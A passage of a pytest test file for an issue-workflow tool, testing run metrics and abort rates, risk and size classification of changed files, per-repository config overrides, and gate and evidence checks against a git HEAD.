    # the record lands on the same file; a later marker call does not undo it
    rec_path, rec = record(hga, capsys)
    assert rec_path == path and rec["stage"] == "recorded"
    assert hga.main(["metrics-start", "acme/web-app", "18"]) == 0
    assert "already exists" in capsys.readouterr().err
    assert json.loads(open(path, encoding="utf-8").read())["stage"] == "recorded"
    assert len(list((tmp_path / "kb" / "metrics").rglob("*.json"))) == 1
    # #124: the same with a record that starts with a BOM (validate_kb.py accepts one)
    Path(path).write_bytes(b"\xef\xbb\xbf" + Path(path).read_bytes())
    assert hga.main(["metrics-start", "acme/web-app", "18"]) == 0
    assert "already exists" in capsys.readouterr().err
    assert json.loads(Path(path).read_text(encoding="utf-8-sig"))["stage"] == "recorded"


def test_metrics_start_needs_the_state_file(hga, tmp_path, monkeypatch, capsys):
    (tmp_path / "kb").mkdir()
    monkeypatch.setattr(hga, "ISSUE_DIR", tmp_path / "issue")
    assert hga.main(["metrics-start", "acme/web-app", "18"]) == 4
    assert "no issue pane state file" in capsys.readouterr().err
    assert not (tmp_path / "kb" / "metrics").exists()


def a_marker(issue, started, sessions=("s-x",)):
    return {"schema": 1, "stage": "started", "repo": "acme/web-app", "issue": issue, "verb": "fix",
            "started_at": started, "ended_at": None, "finished": False, "recorded_at": started,
            "sessions": list(sessions)}


def test_metrics_outcomes_and_abort_rate(hga, tmp_path, capsys):
    m = metrics_kb(tmp_path)  # three records from before the markers: no outcome
    d = m / "acme" / "web-app"
    write(d / "20-20261010T070000Z.json", a_record(issue=20, started="2026-10-10T09:00:00+02:00", stage="recorded",
                                                    sessions=["s-20"]))
    write(d / "21-20261011T070000Z.json", a_record(issue=21, started="2026-10-11T09:00:00+02:00", stage="recorded",
                                                    finished=False, sessions=["s-21"]))
    write(d / "22-20261012T070000Z.json", a_marker(22, "2026-10-12T09:00:00+02:00"))  # never recorded
    write(d / "23-20261015T230000Z.json", a_marker(23, "2026-10-16T01:00:00+02:00"))  # young: may still run
    # the marker of a run whose record landed under another start (same issue, same session): counted once
    write(d / "20-20261010T065959Z.json", a_marker(20, "2026-10-10T08:59:59+02:00", sessions=["s-20"]))

    now = datetime(2026, 10, 16, 8, 0, tzinfo=timezone.utc)
    rows, warnings = hga.collect_metrics(tmp_path / "kb", None, None, None, False, now=now)
    assert warnings[-1].startswith("skipped 1 record(s) with an unknown schema")
    runs = {r["issue"]: r for r in rows if r["kind"] == "run"}
    assert {i: r["outcome"] for i, r in runs.items()} == {
        3: None, 7: None, 9: None, 20: "finished", 21: "unfinished", 22: "aborted", 23: "open"}
    assert runs[22]["wall_s"] is None and runs[22]["total_tokens"] is None
    assert not [r for r in rows if r["issue"] == 22 and r["kind"] != "run"]  # a marker has no sections
    assert {r["outcome"] for r in rows if r["issue"] == 20} == {"finished"}  # sections carry it too
    assert hga.outcome_summary(rows, 24) == (
        "runs with a start marker: 1 finished, 1 unfinished, 1 aborted, 1 open · abort rate 33% of 3 "
        "(aborted = no record 24 h after the start; open = younger, not counted)")
    # a longer threshold keeps the four-day-old run open
    rows, _ = hga.collect_metrics(tmp_path / "kb", None, None, None, False, now=now, stale_hours=100)
    assert {r["issue"]: r["outcome"] for r in rows if r["kind"] == "run"}[22] == "open"
    assert hga.outcome_summary([r for r in rows if r["outcome"] is None], 24) is None


def test_cli_metrics_prints_the_abort_rate(hga, tmp_path, capsys):
    d = tmp_path / "kb" / "metrics" / "acme" / "web-app"
    write(d / "22-20261012T070000Z.json", a_marker(22, "2026-10-12T09:00:00+02:00"))
    assert hga.main(["metrics", "--format", "csv"]) == 0
    captured = capsys.readouterr()
    header, row = captured.out.splitlines()
    assert dict(zip(header.split(","), row.split(",")))["outcome"] == "aborted"
    assert "abort rate 100% of 1" in captured.err


# --- risk class ----------------------------------------------------------------------------------


@pytest.mark.parametrize("path, pattern, hit", [
    ("README.md", "*.md", True),
    ("docs/a/b.md", "*.md", True),  # without "/": the file name, anywhere
    ("docs/a/b.py", "docs/**", True),
    ("src/docs/a.py", "docs/**", False),  # with "/": from the repository root
    ("db/migrations/0001.py", "**/migrations/**", True),
    ("migrations/0001.py", "**/migrations/**", True),  # "**/" also matches no folder
    ("src/migrations_old.py", "**/migrations/**", False),
    ("LICENSE", "LICENSE", True),
    ("LICENSE.txt", "LICENSE.*", True),
    ("a/LICENSE.md", "/LICENSE.*", False),
    ("src/auth.py", "**/auth/**", False),
    ("src/auth/login.py", "**/auth/**", True),
    ("a.mdx", "*.md", False),
])
def test_path_matches(hga, path, pattern, hit):
    assert hga.path_matches(path, pattern) is hit


def test_classify_risk(hga):
    low, high = ["*.md", "docs/**"], ["**/auth/**"]
    cls, rows, reasons = hga.classify_risk(["README.md", "docs/x.png"], low, high, set(), "risk:high")
    assert cls == "low" and [r["kind"] for r in rows] == ["low", "low"]
    cls, rows, reasons = hga.classify_risk(["README.md", "src/app.py"], low, high, set(), "risk:high")
    assert cls == "standard" and reasons == ["1 file(s) match no low pattern"]
    # a high file wins over low ones; a high pattern is checked before the low ones
    cls, rows, _ = hga.classify_risk(["docs/a.md", "src/auth/x.md"], low, high, set(), "risk:high")
    assert cls == "high" and rows[1] == {"file": "src/auth/x.md", "kind": "high", "pattern": "**/auth/**"}
    # the label raises it, whatever the files; case does not matter
    cls, _, reasons = hga.classify_risk(["README.md"], low, high, {"Risk:High"}, "risk:high")
    assert cls == "high" and reasons == ["label risk:high"]
    assert hga.classify_risk([], low, high, set(), "risk:high")[0] == "standard"


def test_risk_patterns_per_repository(hga, tmp_path):
    write(tmp_path / "kb" / "hga.config.json", {"risk": {
        "high_paths": ["**/auth/**"],
        "repos": {"Acme/Plugins": {"low_paths": ["docs/**"], "high_paths": ["**/SKILL.md", "**/auth/**"]}}}})
    hga.CFG = {}
    low, high, label = hga.risk_patterns("acme/plugins")
    assert low == ["docs/**"]  # the repository's low list replaces the team's
    assert high == ["**/auth/**", "**/SKILL.md"]  # its high list adds to the team's
    assert label == "risk:high"
    write(tmp_path / "user.json", {"risk": {"repos": {"acme/plugins": {"low_paths": ["notes/**"]}}}})
    hga.CFG = {}
    low, high, _ = hga.risk_patterns("ACME/plugins")
    assert low == ["notes/**"] and "**/SKILL.md" in high  # another case in the user's layer: merged, the user's wins
    low, high, _ = hga.risk_patterns("acme/web-app")
    assert "*.md" in low and high == ["**/auth/**"]  # the team's list replaced the default high ones


REPOS_TEAM = {
    "github": {"project": "Eng"},
    "labels": {"closing": "done"},
    "repos": {"Acme/Plugins": {"github": {"project": None}, "labels": {"closing": None}}},
}


def test_repo_overrides_board_and_closing(hga, tmp_path, monkeypatch, capsys):
    write(tmp_path / "kb" / "hga.config.json", REPOS_TEAM)
    assert hga.main(["config", "--repo", "ACME/plugins"]) == 0
    c = json.loads(capsys.readouterr().out)
    assert c["github"]["project"] is None and c["labels"]["closing"] is None
    assert c["github"]["statuses"]["done"] == "Done" and c["labels"]["in_review"] == "in-review"  # deep merge
    assert hga.closing_label() is None  # evidence --step 7 then expects `Closes #n`
    assert hga.main(["config", "--repo", "acme/web-app"]) == 0
    c = json.loads(capsys.readouterr().out)
    assert c["github"]["project"] == "Eng" and c["labels"]["closing"] == "done"
    assert hga.main(["config", "--repo", "ACME/plugins"]) == 0
    capsys.readouterr()
    assert hga.main(["config"]) == 0
    assert json.loads(capsys.readouterr().out)["github"]["project"] == "Eng"  # no leftover view
    # the user's layer names the repository in another case: merged with the team's entry, the user's wins
    write(tmp_path / "user.json", {"repos": {"acme/plugins": {"labels": {"closing": "shipped"}}}})
    assert hga.main(["config", "--repo", "acme/plugins"]) == 0
    c = json.loads(capsys.readouterr().out)
    assert c["github"]["project"] is None and c["labels"]["closing"] == "shipped"
    # a command naming the repository reads its view: label mode, not the team's board
    board = FakeBoard(hga, monkeypatch, labels={"bug"})
    assert hga.main(["status-set", "acme/plugins", "18", "In Progress"]) == 0
    assert board.labels == {"in-progress", "bug"}
    assert "Status: In Progress (labels)" in capsys.readouterr().out
    assert hga.main(["status-set", "acme/web-app", "18", "In Progress"]) == 0
    assert any(c[:2] == ("project", "item-edit") for c in board.calls)


def test_config_problems_catch_bad_repo_overrides(hga, tmp_path, capsys):
    write(tmp_path / "kb" / "hga.config.json", {"repos": {
        "a/b": {"labels": {"closing": ""}, "github": {"statuses": {"done": None}}},
        "c/d": {"risk": {}},
        "e/f": {"github": None},
        "plugins": {"github": {"project": None}},
    }})
    problems = hga.config_problems(hga.load_config())
    text = "\n".join(problems)
    assert "repos.a/b: labels.closing must be a label name" in text
    assert "repos.a/b: github.statuses.done" in text
    assert "repos.c/d must be an object with github / labels sections, a gate list and a language" in text
    assert "repos.e/f must be an object" in text
    assert "repos.plugins must be named owner/repo" in text  # it would never match
    assert len(problems) == 5  # the team's own fields are not reported again
    assert hga.config_problems(hga._merge(hga.DEFAULTS, {"repos": []}))[0].startswith("repos must be an object")
    assert hga.main(["doctor", "--repo", "a/b"]) == 1
    assert "MISSING] configuration · repos.a/b: labels.closing must be" in capsys.readouterr().out


def test_repo_language_override(hga, tmp_path, capsys):
    # #66: a repository's language is for its GitHub text; Slack and knowledge base notes keep the team's
    c = hga._merge(hga.DEFAULTS, {"language": "hu", "repos": {"Acme/Tools": {"language": "en"}}})
    assert hga.config_problems(c) == []
    tools = hga.repo_config(c, "acme/tools")
    assert (tools["language"], tools["team_language"]) == ("en", "hu")
    web = hga.repo_config(c, "acme/web")
    assert (web["language"], web["team_language"]) == ("hu", "hu")
    assert c["language"] == "hu" and "team_language" not in c
    for bad in ("", "  ", 5, None):
        c = hga._merge(hga.DEFAULTS, {"language": "hu", "repos": {"acme/tools": {"language": bad}}})
        assert hga.config_problems(c) == ['repos.acme/tools: language must be a language code, e.g. "en"'], bad
    # HGA config --repo prints both; without --repo it is the team's, with no team_language
    write(tmp_path / "kb" / "hga.config.json", {"language": "hu", "repos": {"acme/tools": {"language": "en"}}})
    assert hga.main(["config", "--repo", "acme/tools"]) == 0
    out = json.loads(capsys.readouterr().out)
    assert (out["language"], out["team_language"]) == ("en", "hu")
    assert hga.main(["config"]) == 0
    out = json.loads(capsys.readouterr().out)
    assert out["language"] == "hu" and "team_language" not in out


def test_repo_gate_list_in_the_config(hga, tmp_path, capsys):
    write(tmp_path / "kb" / "hga.config.json", {"repos": {
        "a/b": {"gate": ["npm test", "npm  run   build"]},
        "c/d": {"gate": "npm test"},
        "e/f": {"gate": []},
        "g/h": {"gate": ["echo 'unclosed"]},
        "i/j": {"gate": ["npm test", ""]},
    }})
    c = hga.load_config()
    text = "\n".join(hga.config_problems(c))
    assert "repos.a/b" not in text
    for repo in ("c/d", "e/f", "g/h", "i/j"):
        assert f"repos.{repo}.gate must be a list of commands" in text
    # the repository's view carries it; each command as `HGA gate` records it (its words joined again)
    assert hga.repo_config(c, "A/B")["gate"] == ["npm test", "npm  run   build"]
    assert hga.gate_commands(c, "a/b") == ["npm test", "npm run build"]
    assert hga.gate_commands(c, "x/y") is None and "gate" not in hga.repo_config(c, "x/y")
    # blank entries only: no list, not "all 0 required"
    assert hga.gate_commands(c, "i/j") == ["npm test"]
    assert hga.gate_commands({"repos": {"k/l": {"gate": [" ", ""]}}}, "k/l") is None
    # a command it cannot split fails loudly, naming the key, instead of being skipped
    with pytest.raises(ValueError, match=r"repos\.g/h\.gate: cannot read the command"):
        hga.gate_commands(c, "g/h")
    # Windows: a backslash stays a path separator, the surrounding quotes go; it matches how HGA gate records argv
    assert hga.command_words(r'scripts\check.cmd "C:\Program Files\x.exe" -v', posix=False) == [
        r"scripts\check.cmd", r"C:\Program Files\x.exe", "-v"]
    assert hga.command_words(r"scripts\check.cmd", posix=True) == ["scriptscheck.cmd"]  # why posix=False there
    assert hga.main(["config", "--repo", "a/b"]) == 0
    assert json.loads(capsys.readouterr().out)["gate"] == ["npm test", "npm  run   build"]


def test_config_problems_catch_bad_risk(hga):
    c = hga._merge(hga.DEFAULTS, {"risk": {"low_paths": "docs/**", "high_label": "",
                                          "repos": {"a/b": {"high_paths": [1]}}}})
    problems = "\n".join(hga.config_problems(c))
    assert "risk.low_paths must be a list" in problems
    assert "risk.high_label must be a label name" in problems
    assert "risk.repos.a/b must be an object" in problems
    assert hga.config_problems(hga.DEFAULTS) == []


def test_config_problems_catch_bad_size(hga):
    c = hga._merge(hga.DEFAULTS, {"size": {"small": {"files": 0}, "large": "big"}})
    problems = "\n".join(hga.config_problems(c))
    assert "size.small must be" in problems and "size.large must be" in problems


def test_classify_size_counts_only_files_outside_the_low_patterns(hga):
    limits = hga.DEFAULTS["size"]
    rows = [{"file": "app.py", "kind": "other"}, {"file": "tests/test_app.py", "kind": "low"}]
    assert hga.classify_size(rows, {"app.py": 60, "tests/test_app.py": 900}, limits) == ("small", 1, 60)
    assert hga.classify_size(rows, {"app.py": 61}, limits) == ("medium", 1, 61)
    assert hga.classify_size(rows, {"app.py": 501}, limits) == ("large", 1, 501)
    many = [{"file": f"m{i}.py", "kind": "other"} for i in range(16)]
    assert hga.classify_size(many, {}, limits) == ("large", 16, 0)
    assert hga.classify_size(many[:4], {}, limits) == ("medium", 4, 0)


def gitrun(cwd, *args):
    return subprocess.run(["git", "-C", str(cwd), *args], check=True, capture_output=True, text=True).stdout


def test_risk_from_a_worktree(hga, tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("GIT_CONFIG_GLOBAL", str(tmp_path / "nogit"))
    monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
    for k in ("AUTHOR", "COMMITTER"):
        monkeypatch.setenv(f"GIT_{k}_NAME", "T")
        monkeypatch.setenv(f"GIT_{k}_EMAIL", "t@example.test")
    wt = tmp_path / "repo"
    (wt / "docs").mkdir(parents=True)
    (wt / "README.md").write_text("a\n", encoding="utf-8")
    (wt / "old.md").write_text("b\n", encoding="utf-8")
    gitrun(tmp_path, "init", "-q", "-b", "main", str(wt))
    gitrun(wt, "add", "-A")
    gitrun(wt, "commit", "-q", "-m", "base")
    gitrun(wt, "switch", "-q", "-c", "fix")
    (wt / "README.md").write_text("changed, committed\n", encoding="utf-8")
    gitrun(wt, "mv", "old.md", "docs/new.md")
    gitrun(wt, "commit", "-q", "-am", "work")
    (wt / "docs" / "new.md").write_text("changed, not committed\n", encoding="utf-8")
    (wt / "docs" / "untracked.md").write_text("new\n", encoding="utf-8")
    assert hga.worktree_files(str(wt), "main") == ["README.md", "docs/new.md", "docs/untracked.md", "old.md"]
    assert hga.main(["risk", "acme/web-app", "--worktree", str(wt), "--base", "main"]) == 0
    out = capsys.readouterr().out
    assert out.startswith("Risk: low · every file matches a low pattern · 4 file(s)")
    assert "Size: small · 0 file(s), 0 changed line(s) outside the low patterns" in out
    assert "Gates: 4 Decisions: not_applicable" in out
    (wt / "app.py").write_text("x = 1\n" * 70, encoding="utf-8")  # untracked: its lines count
    assert hga.worktree_changes(str(wt), "main")["README.md"] == 2  # one line deleted, one added
    assert hga.main(["risk", "acme/web-app", "--worktree", str(wt), "--base", "main", "--json"]) == 0
    got = json.loads(capsys.readouterr().out)
    assert (got["risk"], got["size"], got["size_files"], got["size_lines"]) == ("standard", "medium", 1, 70)
    assert (got["track"], got["gates"]) == ("standard", ["every step as the skill describes it"])
    (wt / "app.py").write_text("x = 1\n", encoding="utf-8")  # small: the quick track
    assert hga.main(["risk", "acme/web-app", "--worktree", str(wt), "--base", "main"]) == 0
    out = capsys.readouterr().out
    assert "Track: quick\nGates: 4 Decisions: not_applicable if nothing was decided · 8 Review: one local round" in out
    # nothing changed: exit 4
    gitrun(wt, "switch", "-q", "--discard-changes", "main")
    (wt / "app.py").unlink()
    (wt / "docs" / "untracked.md").unlink()
    assert hga.main(["risk", "acme/web-app", "--worktree", str(wt), "--base", "main"]) == 4


def test_risk_from_a_worktree_reads_non_ascii_names_literally(hga, tmp_path, monkeypatch, capsys):
    # git quotes a non-ASCII path by default (core.quotePath): "auth/entr\\303\\251e.py" would match no pattern
    monkeypatch.setenv("GIT_CONFIG_GLOBAL", str(tmp_path / "nogit"))
    monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
    for k in ("AUTHOR", "COMMITTER"):
        monkeypatch.setenv(f"GIT_{k}_NAME", "T")
        monkeypatch.setenv(f"GIT_{k}_EMAIL", "t@example.test")
    wt = tmp_path / "repo"
    (wt / "src" / "auth").mkdir(parents=True)
    gitrun(tmp_path, "init", "-q", "-b", "main", str(wt))
    gitrun(wt, "commit", "-q", "--allow-empty", "-m", "base")
    (wt / "src" / "auth" / "entrée.py").write_text("x = 1\n", encoding="utf-8")
    gitrun(wt, "add", "src/auth/entrée.py")  # staged
    (wt / "src" / "auth" / "újfájl.py").write_text("y = 2\n", encoding="utf-8")  # untracked
    (wt / "jegyzet ő.md").write_text("z\n", encoding="utf-8")  # untracked, a space too
    assert hga.worktree_files(str(wt), "main") == ["jegyzet ő.md", "src/auth/entrée.py", "src/auth/újfájl.py"]
    assert hga.main(["risk", "acme/web-app", "--worktree", str(wt), "--base", "main"]) == 0
    out = capsys.readouterr().out
    assert out.startswith("Risk: high · 2 file(s) match a high pattern · 3 file(s)")
    assert "high  src/auth/entrée.py  (**/auth/**)" in out and "high  src/auth/újfájl.py  (**/auth/**)" in out
    assert "low   jegyzet ő.md  (*.md)" in out


def test_risk_from_a_pr_with_its_labels(hga, monkeypatch, capsys):
    def gh(*args):
        if args[0] == "api":
            return "12\tsrc/auth/login.py\n400\tREADME.md\n3\tsrc/new_name.py\n0\tsrc/old_name.py\n"
        if args[:2] == ("pr", "view"):
            return json.dumps(["bug"])
        return json.dumps(["risk:high"])  # the issue's labels
    monkeypatch.setattr(hga, "gh", gh)
    assert hga.main(["risk", "acme/web-app", "--pr", "7"]) == 0
    out = capsys.readouterr().out
    assert out.startswith("Risk: high · 1 file(s) match a high pattern · 4 file(s), PR #7")
    assert "high  src/auth/login.py  (**/auth/**)" in out
    assert "Size: small · 3 file(s), 15 changed line(s) outside the low patterns" in out  # README.md: low
    assert "Track: high" in out  # high wins over small
    assert hga.main(["risk", "acme/web-app", "--pr", "7", "--issue", "6", "--json"]) == 0
    assert json.loads(capsys.readouterr().out)["reasons"] == ["label risk:high", "1 file(s) match a high pattern"]
    with pytest.raises(SystemExit):
        hga.main(["risk", "acme/web-app"])


def test_metrics_record_keeps_the_risk_and_counts_not_applicable_steps(hga, tmp_path, monkeypatch, capsys):
    write(tmp_path / "kb" / "hga.config.json", {"timezone": "UTC"})
    transcripts(tmp_path, hga, monkeypatch)
    data = state_file(tmp_path, hga, monkeypatch)
    data["steps"][6] = step("not_applicable", None, 40, "Risk: low · every file matches a low pattern")
    data["steps"][11] = step("not_applicable", 90, 91, "Risk: low")
    write(tmp_path / "issue" / "acme-web-app-18.json", data)
    monkeypatch.delenv("CLAUDE_CODE_SESSION_ID", raising=False)
    _, rec = record(hga, capsys, "--risk", "low", "--size", "small", "--effort", "Low")
    assert (rec["risk"], rec["size"], rec["effort"]) == ("low", "small", "low")
    assert [s["state"] for s in rec["steps"]].count("not_applicable") == 2
    rows, _ = metrics_out(hga, capsys, "--repo", "acme/web-app")
    run = next(r for r in rows if r["kind"] == "run")
    assert (run["risk"], run["size"], run["effort"], run["na_steps"]) == ("low", "small", "low", 2)
    with pytest.raises(SystemExit):
        hga.main(["metrics-record", "acme/web-app", "18", "--risk", "medium"])


def test_metrics_rows_of_older_records_and_markers_have_no_risk(hga):
    old = {"schema": 1, "repo": "a/b", "issue": 1, "steps": [{"step": 0, "state": "done"}]}
    row = hga.metrics_rows(old, "a/b/1-x", False, set())[0]
    assert (row["risk"], row["na_steps"]) == (None, 0)
    marker = {"schema": 1, "stage": "started", "repo": "a/b", "issue": 1}
    row = hga.metrics_rows(marker, "a/b/1-y", False, set())[0]
    assert (row["risk"], row["na_steps"]) == (None, None)


def test_closure_classes(hga):
    done = {"state": "done"}
    full = [done] * 13
    assert hga.closure(full) == "verified_complete"
    assert hga.closure([done] * 6 + [{"state": "not_applicable"}] + [done] * 6) == "verified_complete"
    assert hga.closure([done] * 6 + [{"state": "skipped"}] + [done] * 6) == "completed_with_exceptions"
    # the synthetic run of #73: nothing reported before the report
    assert hga.closure([None] * 12 + [done]) == "report_sent"
    assert hga.closure([done] * 4 + [{"state": "in_progress"}] + [done] * 8) == "report_sent"
    assert hga.closure([done] * 4 + [None] + [{"state": "skipped"}] + [done] * 7) == "report_sent"
    # an unknown state is not closed (the pane's openSteps agrees)
    assert hga.closure([done] * 4 + [{"state": "finished"}] + [done] * 8) == "report_sent"
    assert hga.open_steps([done] * 4 + [{"state": "finished"}] + [done] * 8) == [4]
    # step 12 not done (or missing): not closed at all
    assert hga.closure([done] * 12 + [{"state": "in_progress"}]) is None
    assert hga.closure([done] * 12 + [{"state": "skipped"}]) is None
    assert hga.closure([done] * 12) is None and hga.closure([]) is None
    # a record's `steps` rows (state may be null) read the same as state-file entries
    assert hga.closure([{"step": i, "state": "done"} for i in range(13)]) == "verified_complete"


def test_metrics_record_closure(hga, tmp_path, monkeypatch, capsys):
    (tmp_path / "kb").mkdir()
    transcripts(tmp_path, hga, monkeypatch)
    data = state_file(tmp_path, hga, monkeypatch)  # steps 1–4, 10, 11 never reported, step 12 done
    _, rec = record(hga, capsys)
    # `finished` keeps its schema-1 meaning (step 12 done); `closure` says the report came with open steps
    assert (rec["finished"], rec["closure"]) == (True, "report_sent")
    hga.main(["metrics-record", "acme/web-app", "18"])
    assert "step(s) 1, 2, 3, 4, 10, 11 still open: closure report_sent" in capsys.readouterr().err
    for i in (1, 2, 3, 4, 10, 11):
        data["steps"][i] = step("done", 1, 2)
    write(tmp_path / "issue" / "acme-web-app-18.json", data)
    _, rec = record(hga, capsys)
    assert (rec["finished"], rec["closure"]) == (True, "completed_with_exceptions")  # step 6 is skipped
    data["steps"][12] = step("in_progress", 100, None)
    write(tmp_path / "issue" / "acme-web-app-18.json", data)
    _, rec = record(hga, capsys, "--until", at(105).isoformat())
    assert (rec["finished"], rec["closure"]) == (False, None)
    rows, _ = metrics_out(hga, capsys, "--repo", "acme/web-app")
    assert {r["closure"] for r in rows} == {None}  # on every row of the run


def test_metrics_rows_closure_of_older_records_and_markers(hga):
    # a record from before the closure field: derived from its steps
    old = {"schema": 1, "stage": "recorded", "repo": "a/b", "issue": 1, "finished": True,
           "steps": [{"step": i, "state": None if i == 3 else "done"} for i in range(13)]}
    rows = hga.metrics_rows(old, "a/b/1-x", False, set())
    assert rows[0]["closure"] == "report_sent"
    stored = {**old, "closure": "verified_complete"}  # a stored value is taken as it is
    assert hga.metrics_rows(stored, "a/b/1-x", False, set())[0]["closure"] == "verified_complete"
    marker = {"schema": 1, "stage": "started", "repo": "a/b", "issue": 1}
    assert hga.metrics_rows(marker, "a/b/1-y", False, set())[0]["closure"] is None


# --- step evidence: gate, evidence, review-wait's entry -------------------------------------------


@pytest.fixture
def gitenv(tmp_path, monkeypatch):
    """git without the user's configuration, with a fixed author."""
    monkeypatch.setenv("GIT_CONFIG_GLOBAL", str(tmp_path / "nogit"))
    monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
    for k in ("AUTHOR", "COMMITTER"):
        monkeypatch.setenv(f"GIT_{k}_NAME", "T")
        monkeypatch.setenv(f"GIT_{k}_EMAIL", "t@example.test")


@pytest.fixture
def ev(hga, tmp_path, monkeypatch):
    """The evidence record of acme/web-app#18, in a temporary issue folder."""
    monkeypatch.setattr(hga, "ISSUE_DIR", tmp_path / "issue")
    return lambda: json.loads(hga.evidence_file("acme/web-app", 18).read_text(encoding="utf-8"))


def plain_repo(tmp_path):
    wt = tmp_path / "repo"
    gitrun(tmp_path, "init", "-q", "-b", "main", str(wt))
    (wt / "app.py").write_text("x = 1\n", encoding="utf-8")
    gitrun(wt, "add", "app.py")
    gitrun(wt, "commit", "-q", "-m", "base")
    return wt


def head_of(wt):
    return gitrun(wt, "rev-parse", "HEAD").strip()


def gate(hga, wt, *command):
    return hga.main(["gate", "acme/web-app", "18", "--worktree", str(wt), "--", *command])


PY_EXIT = (sys.executable, "-c", "import sys; print('gate output'); sys.exit(int(sys.argv[1]))")


def test_gate_passes_output_and_exit_code_and_records_the_head(hga, ev, gitenv, tmp_path, capfd):
    wt = plain_repo(tmp_path)
    assert gate(hga, wt, *PY_EXIT, "3") == 3
    assert "gate output" in capfd.readouterr().out
    assert gate(hga, wt, *PY_EXIT, "0") == 0
    gates = ev()["gates"]
    assert [g["exit"] for g in gates] == [3, 0]
    assert {g["head"] for g in gates} == {head_of(wt)}
    assert " -c " in gates[0]["command"] and gates[0]["command"].endswith(" 3")
    assert all(g["started"] <= g["ended"] and g["tree"] for g in gates)
    assert ev()["issue"] == "acme/web-app#18" and ev()["schema"] == 1
    # the gate's own options stay its own: `--worktree` after `--` belongs to the command
    assert gate(hga, wt, sys.executable, "-c", "import sys; sys.exit(0)", "--worktree") == 0
    # a gate is not interactive: a command reading stdin gets end-of-file instead of waiting
    assert gate(hga, wt, sys.executable, "-c", "import sys; sys.exit(len(sys.stdin.read()))") == 0


def test_gate_and_evidence_usage_errors_exit_64(hga, ev, gitenv, tmp_path, capsys):
    wt = plain_repo(tmp_path)
    assert hga.main(["gate", "acme/web-app", "18", "--worktree", str(wt)]) == 64
    assert gate(hga, tmp_path / "nowhere", sys.executable) == 64
    assert hga.main(["gate", "acme/web-app", "18", "--", sys.executable]) == 64
    assert hga.main(["evidence", "acme/web-app", "18"]) == 64
    assert hga.main(["evidence", "acme/web-app", "18", "--step", "4"]) == 64
    assert hga.main(["evidence", "acme/web-app", "18", "--step", "7", "--worktree", str(wt)]) == 64
    assert hga.main(["evidence", "acme/web-app", "18", "--step", "5"]) == 64
    assert hga.main(["evidence", "acme-web-app", "18", "--step", "9"]) == 64
    assert gate(hga, wt, sys.executable, "-c", "pass") == 0
    assert hga.main(["gate", "web-app", "18", "--worktree", str(wt), "--", sys.executable, "-c", "pass"]) == 64
    # only the one good gate was recorded; the usage errors wrote nothing (acme-web-app shares the file name)
    data = json.loads(hga.evidence_file("acme/web-app", 18).read_text())
    assert len(data["gates"]) == 1 and data["steps"] == {}


def test_gate_that_cannot_start_is_not_recorded(hga, ev, gitenv, tmp_path, capsys):
    wt = plain_repo(tmp_path)
    # the zsh trap of #73: `-- $cmd` hands the whole command over as one word
    assert gate(hga, wt, "python3 scripts/version.py") == 127
    err = capsys.readouterr().err
    assert "cannot run python3 scripts/version.py" in err and "pass its words separately" in err and "not recorded" in err
    assert gate(hga, wt, "no-such-command-hga") == 127
    assert "pass its words separately" not in capsys.readouterr().err
    assert hga.load_evidence("acme/web-app", 18)["gates"] == []
    # so it cannot keep step 5 failing on this HEAD: one good run passes
    gate(hga, wt, sys.executable, "-c", "pass")
    assert evidence(hga, 5, "--worktree", str(wt)) == 0


def test_evidence_step5_checks_the_required_gate_list(hga, ev, gitenv, tmp_path, capfd):
    wt = plain_repo(tmp_path)
    test_cmd = (sys.executable, "-c", "pass")
    build_cmd = (sys.executable, "-c", "import sys; sys.exit(0)")
    # the configuration may space or quote a command differently from how the gate records it
    write(tmp_path / "kb" / "hga.config.json", {"repos": {"acme/web-app": {"gate": [
        shlex.join(test_cmd).replace(" -c ", "   -c   "), shlex.join(build_cmd)]}}})
    hga.CFG = {}
    gate(hga, wt, *test_cmd)
    assert evidence(hga, 5, "--worktree", str(wt)) == 1
    out = capfd.readouterr().out
    assert "FAILED gate_passed_on_head" in out and f"required but not run: `{shlex.join(build_cmd)}`" in out
    gate(hga, wt, *build_cmd)
    assert evidence(hga, 5, "--worktree", str(wt)) == 0
    assert "all 2 required" in capfd.readouterr().out
    # a command beyond the list that failed still fails the step, until its latest run passes
    code = tmp_path / "exit-code"
    extra = (sys.executable, "-c", "import sys; sys.exit(int(open(sys.argv[1]).read()))", str(code))
    code.write_text("2", encoding="utf-8")
    gate(hga, wt, *extra)
    assert evidence(hga, 5, "--worktree", str(wt)) == 1
    code.write_text("0", encoding="utf-8")
    gate(hga, wt, *extra)
    assert evidence(hga, 5, "--worktree", str(wt)) == 0
    # a new commit: the required runs must be on it
    (wt / "app.py").write_text("x = 3\n", encoding="utf-8")
    gitrun(wt, "commit", "-q", "-am", "fix")
    gate(hga, wt, *test_cmd)
    assert evidence(hga, 5, "--worktree", str(wt)) == 1
    assert "required but not run" in capfd.readouterr().out
    # a list it cannot read fails the step with the key named (not a silent pass)
    write(tmp_path / "kb" / "hga.config.json", {"repos": {"acme/web-app": {"gate": ["echo 'unclosed"]}}})
    hga.CFG = {}
    assert evidence(hga, 5, "--worktree", str(wt)) == 1
    assert "FAILED read · repos.acme/web-app.gate: cannot read the command" in capfd.readouterr().out
    # without a list: as before, and the detail says there is none
    write(tmp_path / "kb" / "hga.config.json", {})
    hga.CFG = {}
    assert evidence(hga, 5, "--worktree", str(wt)) == 0
    assert "(no required gate list: repos.<owner/repo>.gate)" in capfd.readouterr().out


def test_default_ref_without_origin_head(hga, gitenv, tmp_path):
    main, wt = worktree_setup(tmp_path)
    assert hga.default_ref(str(wt)) == "origin/main"
    gitrun(main, "remote", "set-head", "origin", "--delete")
    gitrun(main, "branch", "-q", "-m", "main", "master")
    gitrun(main, "update-ref", "refs/remotes/origin/master", "refs/remotes/origin/main")
    gitrun(main, "update-ref", "-d", "refs/remotes/origin/main")
    assert hga.default_ref(str(wt)) == "origin/master"


def evidence(hga, step, *args):
    return hga.main(["evidence", "acme/web-app", "18", "--step", str(step), *args])


def test_evidence_step5_needs_a_passing_gate_on_the_current_head_and_files(hga, ev, gitenv, tmp_path, capfd):
    wt = plain_repo(tmp_path)
    assert evidence(hga, 5, "--worktree", str(wt)) == 1
    assert "FAILED gate_passed_on_head · no gate run" in capfd.readouterr().out
    gate(hga, wt, *PY_EXIT, "0")
    assert evidence(hga, 5, "--worktree", str(wt)) == 0
    assert "\nok     gate_passed_on_head" in capfd.readouterr().out
